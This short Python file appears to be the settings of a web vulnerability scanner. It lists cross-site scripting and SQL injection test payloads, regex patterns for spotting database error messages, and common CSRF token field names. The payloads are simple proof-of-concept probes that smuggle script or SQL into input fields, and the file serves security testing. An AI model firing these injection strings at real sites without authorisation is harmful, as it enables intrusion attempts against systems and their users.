XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    '\" onmouseover=alert(1) x=\"',
    """'><img src=x onerror=alert(1)>""",
]

SQLI_PAYLOADS = [
    "' OR '1'='1",
    '" OR "" = ""',
    "' OR 1=1 -- ",
]

# Heuristics for SQL error detection
SQL_ERRORS = [
    r"you have an error in your sql syntax",
    r"warning: mysql",
    r"unclosed quotation mark after the character string",
    r"quoted string not properly terminated",
]

CSRF_TOKEN_NAMES = [
    'csrfmiddlewaretoken',
    'csrf_token',
    'authenticity_token',
    '_csrf',
    'token'
]
